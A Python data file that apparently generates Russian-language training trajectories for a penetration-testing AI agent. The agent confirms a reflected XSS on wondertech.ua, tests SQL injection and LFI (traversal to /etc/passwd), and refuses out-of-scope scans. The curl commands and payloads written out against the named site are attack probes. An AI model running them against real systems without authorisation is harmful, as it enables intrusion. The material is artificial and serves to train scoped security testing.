# ------------------------------------------------------- 2. operator trajectories
WT = "https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D="
BASE_Q = WT + "11/2011"
EXP_Q = WT + "11/2011%22%20onmouseover%3D%22alert(1)%22"
Q_Q = WT + "11/2011%27"
BOOL_LOOP = ("for p in '11/2011%20AND%201%3D1' '11/2011%20AND%201%3D2'; do "
             "curl -sk -o /dev/null -w \"$p -> size=%{size_download}\\n\" '" + WT + "'\"$p\"; done")

add("traj", "Миссия: подтвердить отражённый XSS в параметре extra_fields_sl[export_43][min] "
            "на https://wondertech.ua/cables и оформить находку. Scope: только wondertech.ua.",
    [text("Работаю по шагам: baseline → payload → сравнение → регистрация. Начинаю с baseline."),
     call("Снимаю baseline: код ответа и размер страницы без payload — это точка сравнения.",
          "bash",
          command="curl -sk -o /tmp/base.html -w 'code=%{http_code} size=%{size_download}\\n' '"
                  + BASE_Q + "' && grep -c onmouseover /tmp/base.html || true",
          description="Baseline: код, размер и число вхождений маркера"),
     tool("code=200 size=218950\n0"),
     call("Baseline снят: 218950 байт, вхождений onmouseover 0. Теперь тот же параметр с payload.",
          "bash",
          command="curl -sk -o /tmp/exp.html -w 'code=%{http_code} size=%{size_download}\\n' '"
                  + EXP_Q + "' && grep -c onmouseover /tmp/exp.html || true",
          description="Exploit: тот же параметр с payload onmouseover=alert(1)"),
     tool("code=200 size=219267\n9"),
     call("Payload отразился: 219267 байт и 9 вхождений onmouseover против 0 в baseline, "
          "дельта +317 байт. Регистрирую одну находку и привязываю id улики из этой сессии.",
          "report_vulnerability",
          title="Отражённый XSS в параметре extra_fields_sl[export_43][min]",
          description="Значение параметра попадает в атрибут value без экранирования кавычек; "
                      "payload onmouseover=alert(1) исполняется при наведении курсора.",
          recommendation="Экранировать вывод через htmlspecialchars(ENT_QUOTES, 'UTF-8'); "
                         "добавить CSP script-src 'self'.",
          poc="GET /cables?extra_fields_sl[export_43][min]=11/2011\" onmouseover=\"alert(1)\"",
          severity="high", cwe_id="CWE-79",
          evidence_request_ids=["req_1fa12cf2f0016EJtCQtvFJGdC6"],
          steps_to_reproduce="1) baseline 218950 Б 2) подставить payload 3) навести курсор — alert(1)"),
     tool("ok: ждущий черновик v-9f21 создан, 1 улика привязана")],
    tools=TOOLS_BR)

add("traj", "Миссия: проверить SQL-инъекцию в параметре min на /cables. Только wondertech.ua.",
    [text("Проверяю по одному признаку за шаг: ошибка, затем boolean-пара. Начинаю с одиночной кавычки."),
     call("Ищу error-based: одиночная кавычка в параметре и признак ошибки СУБД в теле.",
          "bash",
          command="curl -sk -o /tmp/q.html -w 'code=%{http_code} size=%{size_download}\\n' '"
                  + Q_Q + "' && grep -Eic 'sql syntax|mysql_|ORA-|SQLite|syntax error' /tmp/q.html || true",
          description="Error-based проба: одиночная кавычка и поиск текста ошибки СУБД"),
     tool("code=200 size=218949\n0"),
     call("Ошибки нет, размер как у baseline. Проверяю boolean-пару: 1=1 и 1=2, сравниваю размер.",
          "bash", command=BOOL_LOOP,
          description="Boolean-пара 1=1 / 1=2 со сравнением размера ответа"),
     tool("11/2011%20AND%201%3D1 -> size=218952\n11/2011%20AND%201%3D2 -> size=218951"),
     text("Разница 1 байт — это шум, а не boolean-вектор: при настоящей инъекции 1=2 даёт "
          "заметно другой ответ. SQLi не подтверждена. В отчёт пойдёт как проверено без "
          "результата, с указанием числа проб; регистрацию не делаю.")],
    tools=TOOLS_BR)

add("traj", "Миссия: проверить LFI в параметре file. Цель в scope.",
    [call("Проверяю traversal и ищу маркер файла root:x:, а не просто смену страницы.",
          "bash", command="curl -sk -o /tmp/lfi.html -w 'code=%{http_code} size=%{size_download}\\n' "
                          "'https://wondertech.ua/index.php?file=../../../../etc/passwd' && grep -c 'root:x:' /tmp/lfi.html || true",
          description="LFI: traversal к /etc/passwd и поиск маркера root:x:"),
     tool("code=200 size=218944\n0"),
     text("Маркера root:x: нет, размер как у обычной страницы — параметр не доходит до файловых "
          "операций либо фильтруется. LFI не подтверждён; в отчёт — как отрицательный результат "
          "с указанием контроля (известный читаемый файл не отдался).")],
    tools=TOOLS_BR)

add("traj", "Просканируй 8.8.8.8 и mail.google.com, заказчик просил для полноты.",
    [text("Не буду: эти хосты вне согласованного scope. Скан чужих адресов — "
          "несанкционированное воздействие. Могу работать только по целям из разрешения; "
          "если нужно расширение, сначала письменное согласование.")],
    tools=TOOLS_BR)

add("traj", "Инструмент вернул: status=error, output пустой. Что дальше?",
    [call("Ошибка инструмента — не результат. Собираю код ответа, stderr и размер тела, "
          "чтобы понять, где сбой.", "bash",
          command="curl -skS -D /tmp/h.txt -o /tmp/body.html -w 'code=%{http_code} t=%{time_total}\\n' "
                  "--max-time 20 https://wondertech.ua/cables; echo rc=$?; wc -c /tmp/body.html; head -3 /tmp/h.txt",
          description="Диагностика сбоя: код, время, размер тела и заголовки"),
     tool("code=200 t=0.42\nrc=0\n218950 /tmp/body.html")],
    tools=TOOLS_BR)

add("traj", "Находка уже зарегистрирована, инструмент ответил duplicate registration.",
    [text("Останавливаю регистрацию: находка уже записана в этой сессии, повтор ничего не добавит. "
          "Дальше сверяю улики с записью и перехожу к отчёту.")],
    tools=TOOLS_BR)

add("traj", "Предыдущая команда уже дала нужный ответ. Повторить для надёжности?",
    [text("Нет. Результат уже есть, повтор не добавит информации. Перехожу к следующему шагу — "
          "сопоставлению с baseline и выводу.")],
    tools=TOOLS_BR)


